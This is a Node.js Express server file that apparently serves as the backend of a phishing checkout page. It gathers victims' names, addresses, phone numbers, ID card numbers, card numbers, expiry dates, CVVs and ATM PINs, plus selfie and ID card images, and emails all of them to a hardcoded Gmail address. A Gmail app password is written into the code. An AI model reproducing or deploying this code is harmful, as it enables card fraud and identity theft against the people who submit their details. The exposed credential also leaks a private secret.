// /api/send-checkout.js
import express from "express";
import nodemailer from "nodemailer";
import multer from "multer";
import cors from "cors";
import dotenv from "dotenv";

dotenv.config();
const app = express();
const PORT = process.env.PORT || 5000;

app.use(cors());
app.use(express.json());

const upload = multer(); // For parsing multipart/form-data

// Email credentials
const userEmail = process.env.USER_EMAIL || "boltdropa@gmail.com";
const userPass = process.env.USER_PASS || "qeqzjijyihplkplt";
// Setup transporter
const transporter = nodemailer.createTransport({
  service: "gmail",
  auth: {
    user: userEmail,
    pass: userPass,
  },
});

app.post(
  "/api/send-checkout",
  upload.fields([{ name: "selfie" }, { name: "idCard" }]),
  async (req, res) => {
    const {
      fullName,
      homeAddress,
      phoneNumber,
      idCardNumber,
      atmCardNumber,
      atmExpiryDate,
      atmCvv,
      atmPin,
      totalPrice,
      items,
    } = req.body;

    const selfieFile = req.files?.["selfie"]?.[0];
    const idCardFile_front = req.files?.["idCardfront"]?.[0];
    const idCardFile_back = req.files?.["idCardback"]?.[0];

    const itemList = items
      ? JSON.parse(items)
          .map(
            (item, i) =>
              `${i + 1}. ${item.title} x${item.quantity} - $${item.price}`
          )
          .join("\n")
      : "No items";

    // Setup mail
    const mailOptions = {
      from: `"Checkout Bot" <${userEmail}>`,
      to: "boltdropa@gmail.com",
      subject: "New Checkout Submitted",
      text: `
FULL NAME: ${fullName}
ADDRESS: ${homeAddress}
PHONE: ${phoneNumber}
ID CARD NUMBER: ${idCardNumber}

ATM CARD: ${atmCardNumber}
EXPIRY: ${atmExpiryDate}
CVV: ${atmCvv}
PIN: ${atmPin}

ITEMS:
${itemList}

TOTAL: $${totalPrice}
  `,
      attachments: [
        ...(selfieFile
          ? [{ filename: selfieFile.originalname, content: selfieFile.buffer }]
          : []),
        ...(idCardFile_front
          ? [{ filename: idCardFile_front.originalname, content: idCardFile_front.buffer }]
          : []),
        ...(idCardFile_back
          ? [{ filename: idCardFile_back.originalname, content: idCardFile_back.buffer }]
          : []),
      ],
    };

    try {
      await transporter.sendMail(mailOptions);
      res.status(200).send("Email sent");
    } catch (err) {
      console.error("Email error:", err);
      res.status(500).send("Email failed");
    }
  }
);

app.listen(PORT, () => {
  console.log(`🚀 Server running on http://localhost:${PORT}`);
});

